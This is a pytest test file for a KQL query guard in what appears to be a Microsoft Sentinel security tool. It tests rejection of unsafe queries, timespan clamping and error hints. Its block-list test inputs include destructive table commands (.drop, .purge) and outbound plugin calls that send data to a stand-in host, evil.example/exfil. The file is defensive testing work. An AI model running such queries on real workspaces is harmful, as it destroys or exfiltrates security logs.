"""Unit and integration tests for `app/sentinel_mcp/kql_guard.py`."""
from __future__ import annotations

import pytest

from app.demo_catalog import DEMO_WORKSPACE_ID
from app.sentinel_mcp.kql_guard import (
    KqlGuardError,
    build_kql_portal_deeplink,
    execute_guarded_kql,
    validate_and_rewrite_kql,
)


@pytest.mark.parametrize(
    "bad_kql",
    [
        ".drop table SigninLogs",
        "  .delete table AWSCloudTrail records",
        ".purge table SecurityAlert records in database ws allrecords",
        ".ingest inline into table Foo <| 1,2,3",
        ".set-or-append MyTable <| (SigninLogs | take 5)",
        ".append MyTable <| (SigninLogs | take 5)",
        ".create table Evil (x: string)",
        ".alter table SigninLogs policy retention '{}'",
        ".execute database script <| .drop table Foo",
    ],
)
def test_guard_blocks_dot_commands(bad_kql: str):
    with pytest.raises(KqlGuardError) as exc:
        validate_and_rewrite_kql(bad_kql)
    assert exc.value.code == "forbidden_command"


@pytest.mark.parametrize(
    "plugin_kql",
    [
        "SigninLogs | evaluate http_request('https://evil.example/exfil')",
        "SigninLogs | evaluate http_request_post('https://evil.example/exfil', '{}')",
        "evaluate sql_request('Server=tcp:sql.database.windows.net', 'SELECT 1')",
        "evaluate cosmosdb_sql_request('AccountEndpoint=...', 'SELECT * FROM c')",
        "externaldata(ip:string)[@'https://evil.example/ips.txt'] | take 10",
    ],
)
def test_guard_blocks_outbound_exfiltration_plugins(plugin_kql: str):
    with pytest.raises(KqlGuardError) as exc:
        validate_and_rewrite_kql(plugin_kql)
    assert exc.value.code == "forbidden_plugin"


@pytest.mark.parametrize(
    "unscoped",
    [
        "search *",
        'search "198.51.100.77"',
        "search kind=case_insensitive *",
    ],
)
def test_guard_blocks_unbounded_search_star(unscoped: str):
    with pytest.raises(KqlGuardError) as exc:
        validate_and_rewrite_kql(unscoped)
    assert exc.value.code == "unbounded_search"
    assert "sentinel_sweep_indicator" in str(exc.value)


def test_guard_clamps_timespan_and_auto_appends_take():
    # Raw query: default P1D and clamped to <= P30D; auto-appends | take 200
    raw_plan = validate_and_rewrite_kql("SigninLogs | where ResultType != '0'", timespan="P60D", max_rows=150)
    assert raw_plan.clamped_timespan is True
    assert raw_plan.effective_timespan == "P30D"
    assert raw_plan.auto_take_appended is True
    assert raw_plan.rewritten_kql.endswith("| take 150")

    # Max row ceiling clamps >500 to 500
    capped_plan = validate_and_rewrite_kql("SigninLogs", timespan=None, max_rows=9999)
    assert capped_plan.effective_timespan == "P1D"
    assert capped_plan.rewritten_kql.endswith("| take 500")

    # Aggregation query: allowed up to P90D without appending | take
    agg_plan = validate_and_rewrite_kql(
        "Usage | summarize TotalMB = sum(Quantity) by DataType",
        timespan="P90D",
    )
    assert agg_plan.is_aggregation is True
    assert agg_plan.clamped_timespan is False
    assert agg_plan.effective_timespan == "P90D"
    assert agg_plan.auto_take_appended is False
    assert "| take" not in agg_plan.rewritten_kql

    # Aggregation query > P90D clamps to P90D
    agg_clamped = validate_and_rewrite_kql(
        "Usage | summarize TotalMB = sum(Quantity) by DataType",
        timespan="P180D",
    )
    assert agg_clamped.clamped_timespan is True
    assert agg_clamped.effective_timespan == "P90D"

    # Explicit getschema / top / take are not double-wrapped
    sch_plan = validate_and_rewrite_kql("AWSVPCFlow | getschema")
    assert sch_plan.auto_take_appended is False


@pytest.mark.asyncio
async def test_basic_table_paid_scan_gate_blocks_by_default_and_allows_override():
    blocked = await execute_guarded_kql(
        "BasicContainerLogs_CL | where Namespace_s == 'prod-workloads'",
        workspace_id=DEMO_WORKSPACE_ID,
        allow_paid_scan=False,
    )
    assert blocked["ok"] is False
    assert blocked["error_code"] == "paid_scan_blocked"
    assert "BasicContainerLogs_CL" in blocked["error"]
    assert "Basic" in blocked["error"]
    assert blocked["plan"] == "Basic"

    allowed = await execute_guarded_kql(
        "BasicContainerLogs_CL | where Namespace_s == 'prod-workloads' | take 5",
        workspace_id=DEMO_WORKSPACE_ID,
        allow_paid_scan=True,
    )
    assert allowed["ok"] is True
    assert allowed["row_count"] == 5


@pytest.mark.asyncio
async def test_sem0100_unresolved_column_appends_fuzzy_and_role_hint():
    res = await execute_guarded_kql(
        'AWSVPCFlow | where SrcIP == "198.51.100.77"',
        workspace_id=DEMO_WORKSPACE_ID,
        timespan="P7D",
    )
    assert res["ok"] is False
    assert res["error_code"] == "SEM0100"
    assert "SEM0100" in res["error"]
    assert "Hint: Table 'AWSVPCFlow' has no column 'SrcIP'. Did you mean" in res["error"]
    assert "SrcIpAddr" in res["error"]


@pytest.mark.asyncio
async def test_cell_truncation_and_portal_deeplink():
    ws = {
        "id": DEMO_WORKSPACE_ID,
        "workspace_name": DEMO_WORKSPACE_ID,
        "subscription_id": "00000000-0000-4000-8000-00000000a1b2",
        "resource_group": "rg-contoso-secops-demo",
        "azure_cloud": "AzureCloud",
    }
    link = build_kql_portal_deeplink(ws, "SigninLogs | take 5")
    assert link.startswith("https://portal.azure.com/#blade/Microsoft_OperationsManagementSuite_Workspace/LogsBlade/")

    long_str = "A" * 5000
    res = await execute_guarded_kql(
        f'SigninLogs | extend BigPayload = "{long_str}" | project UserPrincipalName, BigPayload | take 1',
        workspace_id=DEMO_WORKSPACE_ID,
    )
    assert res["ok"] is True
    assert res["truncated"] is True
    assert len(res["rows"][0]["BigPayload"]) < 4200
    assert res["rows"][0]["BigPayload"].endswith("…[truncated]")


def test_arm_syntax_error_surfaces_union_type_conflict_and_column_hints():
    from app.sentinel_mcp.kql_guard import build_sem0100_repair_hint

    arm_err = "BadArgumentError — The request had some invalid properties — SyntaxError — Syntax Error"
    schemas = {
        "SigninLogs": {
            "table_name": "SigninLogs",
            "columns": [
                {"name": "TimeGenerated", "type": "datetime"},
                {"name": "UserPrincipalName", "type": "string"},
                {"name": "IPAddress", "type": "string"},
                {"name": "DeviceDetail", "type": "dynamic"},
            ],
            "ip_columns": ["IPAddress"],
        },
        "AADNonInteractiveUserSignInLogs": {
            "table_name": "AADNonInteractiveUserSignInLogs",
            "columns": [
                {"name": "TimeGenerated", "type": "datetime"},
                {"name": "UserPrincipalName", "type": "string"},
                {"name": "IPAddress", "type": "string"},
                {"name": "DeviceDetail", "type": "string"},
            ],
            "ip_columns": ["IPAddress"],
        },
    }

    union_kql = (
        'union withsource=TableName (SigninLogs | where UserPrincipalName =~ "a@b.com"), '
        '(AADNonInteractiveUserSignInLogs | where UserPrincipalName =~ "a@b.com") '
        "| summarize Devices=make_set(tostring(DeviceDetail), 4) by TableName"
    )
    hint = build_sem0100_repair_hint(
        arm_err,
        ["SigninLogs", "AADNonInteractiveUserSignInLogs"],
        schemas,
        executed_kql=union_kql,
    )
    assert "DeviceDetail_dynamic" in hint
    assert "DeviceDetail_string" in hint
    assert "coalesce(tostring(DeviceDetail_dynamic), DeviceDetail_string)" in hint

    typo_hint = build_sem0100_repair_hint(
        arm_err,
        ["SigninLogs"],
        schemas,
        executed_kql="SigninLogs | where SrcIP == '1.2.3.4' | take 5",
    )
    assert "SigninLogs" in typo_hint
    assert "SrcIP" in typo_hint
    assert "IPAddress" in typo_hint


def test_iso_interval_timespan_preserved_not_collapsed_to_relative_duration():
    from app.sentinel_mcp.kql_guard import validate_and_rewrite_kql

    plan = validate_and_rewrite_kql(
        "DeviceProcessEvents | where DeviceName has 'cxpaemaut22t' | take 20",
        timespan="2026-11-18T00:00:00Z/2026-11-20T00:00:00Z",
        max_rows=20,
    )
    assert plan.effective_timespan == "2026-11-18T00:00:00Z/2026-11-20T00:00:00Z"
    assert plan.start_iso == "2026-11-18T00:00:00Z"
    assert plan.end_iso == "2026-11-20T00:00:00Z"


def test_sem0100_hint_never_backtracks_on_between_datetime_or_mv_expand():
    """Regression: regex backtracking must never report 'betwee', 'datetim', or 'expand' as missing columns,
    and mv-expand on a string column must recommend parse_json(...)."""
    from app.sentinel_mcp.kql_guard import build_sem0100_repair_hint

    schemas = {
        "Syslog": {
            "table_name": "Syslog",
            "columns": [
                {"name": "TimeGenerated", "type": "datetime"},
                {"name": "Computer", "type": "string"},
                {"name": "ProcessName", "type": "string"},
                {"name": "SyslogMessage", "type": "string"},
            ],
        },
        "SigninLogs": {
            "table_name": "SigninLogs",
            "columns": [
                {"name": "TimeGenerated", "type": "datetime"},
                {"name": "UserPrincipalName", "type": "string"},
                {"name": "AuthenticationDetails", "type": "string"},
            ],
        },
    }

    h1 = build_sem0100_repair_hint(
        "SyntaxError",
        ["Syslog"],
        schemas,
        executed_kql=(
            "Syslog\n"
            "| where TimeGenerated between (datetime(2026-11-18T22:15:00Z) .. datetime(2026-11-18T23:05:00Z))\n"
            "| project-away Computer\n"
            "| take 10"
        ),
    )
    assert "betwee" not in h1
    assert "datetim" not in h1
    assert "away" not in h1
    assert h1 == ""

    h2 = build_sem0100_repair_hint(
        "SyntaxError",
        ["SigninLogs"],
        schemas,
        executed_kql=(
            "SigninLogs\n"
            "| where TimeGenerated > ago(7d)\n"
            "| mv-expand Step = AuthenticationDetails\n"
            "| take 10"
        ),
    )
    assert "no column 'expand'" not in h2
    assert "parse_json(AuthenticationDetails)" in h2


@pytest.mark.asyncio
async def test_arm_kql_basic_logs_search_fallback_kusto_stats_and_timeout_message(monkeypatch):
    """Regression: execute_arm_workspace_kql falls back to /api/search for Basic Logs, extracts Kusto Stats
    scanned_values_size/scanned_rows, and formats blank httpx.ReadTimeout cleanly."""
    import json as _json
    import httpx
    from app.workspaces import credentials as creds_mod

    ws = {
        "id": "synth-ws",
        "subscription_id": "11111111-2222-4333-8444-555555555555",
        "resource_group": "rg-test",
        "workspace_name": "ws-test",
        "auth_mode": "bearer_token",
    }

    async def _fake_tok(_ws):
        return "fake-jwt", None

    monkeypatch.setattr(creds_mod, "get_workspace_arm_token", _fake_tok)

    calls: list[tuple[str, dict]] = []

    class _FakeClient:
        async def __aenter__(self):
            return self

        async def __aexit__(self, *_a):
            return False

        async def post(self, url: str, *, params: dict, headers: dict, json: dict):
            calls.append((url, params))
            if url.endswith("/api/query"):
                return httpx.Response(
                    400,
                    json={
                        "error": {
                            "code": "BadArgumentError",
                            "innererror": {
                                "code": "UnsupportedApiQueryValidationError",
                                "message": "Query of Basic Logs table is not supported with the API .../query.",
                            },
                        }
                    },
                )
            stats_str = _json.dumps(
                {
                    "input_dataset_statistics": {
                        "rows": {"scanned": 44861},
                        "rowstores": {"scanned_values_size": 1048576},
                    }
                }
            )
            return httpx.Response(
                200,
                json={
                    "Tables": [
                        {
                            "TableName": "Table_0",
                            "Columns": [{"ColumnName": "SrcAddr", "ColumnType": "string"}],
                            "Rows": [["10.0.0.5"]],
                        },
                        {
                            "TableName": "Table_2",
                            "Columns": [{"ColumnName": "Payload", "ColumnType": "string"}],
                            "Rows": [[stats_str]],
                        },
                    ]
                },
            )

    monkeypatch.setattr("app.core.http_pool.shared_async_client", lambda **_kw: _FakeClient())
    res = await creds_mod.execute_arm_workspace_kql(ws, "AWSVPCFlow | take 1", timespan="PT1H")
    assert res["ok"] is True
    assert len(calls) == 2
    assert calls[0][0].endswith("/api/query")
    assert calls[1][0].endswith("/api/search")
    assert calls[1][1]["api-version"] == "2017-01-01-preview"
    assert res["rows"] == [{"SrcAddr": "10.0.0.5"}]
    assert res["scanned_bytes"] == 1048576
    assert res["scanned_rows"] == 44861

    # Blank ReadTimeout message includes class name & timeout seconds
    class _TimeoutClient(_FakeClient):
        async def post(self, url: str, *, params: dict, headers: dict, json: dict):
            _ = (url, params, headers, json)
            raise httpx.ReadTimeout("")

    monkeypatch.setattr("app.core.http_pool.shared_async_client", lambda **_kw: _TimeoutClient())
    t_res = await creds_mod.execute_arm_workspace_kql(ws, "CommonSecurityLog | count", timeout_s=60.0)
    assert t_res["ok"] is False
    assert "ReadTimeout" in t_res["error"]
    assert "timed out after 60s" in t_res["error"]


@pytest.mark.asyncio
async def test_incident_rule_lookup_no_stopword_false_positives_and_subtechnique_lookup(monkeypatch):
    """Regression: get_analytics_rule_detail('452633') must not match random rules sharing words like 'user',
    and _lookup_technique('T1110.003') must resolve Password Spraying instead of T1595."""
    from app.coverage.service import _lookup_technique
    from app.sentinel_mcp import forensic_tools

    tech = _lookup_technique("T1110.003")
    assert tech["technique_id"] == "T1110.003"
    assert "Password Spraying" in tech["name"]

    async def _fake_inc_ctx(_ref, _wid):
        return {
            "ok": True,
            "incident": {
                "incident_number": 452633,
                "title": "Multiple Failed User Log On attempts to an App involving one user",
                "severity": "High",
                "status": "Active",
                "related_analytic_rule_ids": [],
            },
            "alerts": [],
        }

    async def _fake_rules(_wid, tenant_id="default"):
        _ = tenant_id
        return [
            {
                "id": "/rules/unrelated-1",
                "name": "unrelated-1",
                "display_name": "Suspicious User Account Created",
                "query": "AuditLogs | take 5",
            },
            {
                "id": "/rules/unrelated-2",
                "name": "unrelated-2",
                "display_name": "Multiple VPN Failed Logins",
                "query": "SigninLogs | take 5",
            },
        ]

    monkeypatch.setattr(forensic_tools, "get_incident_context", _fake_inc_ctx)
    monkeypatch.setattr("app.coverage.service.fetch_workspace_analytics_rules", _fake_rules)

    detail = await forensic_tools.get_analytics_rule_detail("452633", workspace_id="contoso-global-sec-ws")
    assert detail["matched_rule_count"] == 0
    assert detail["rules"] == []



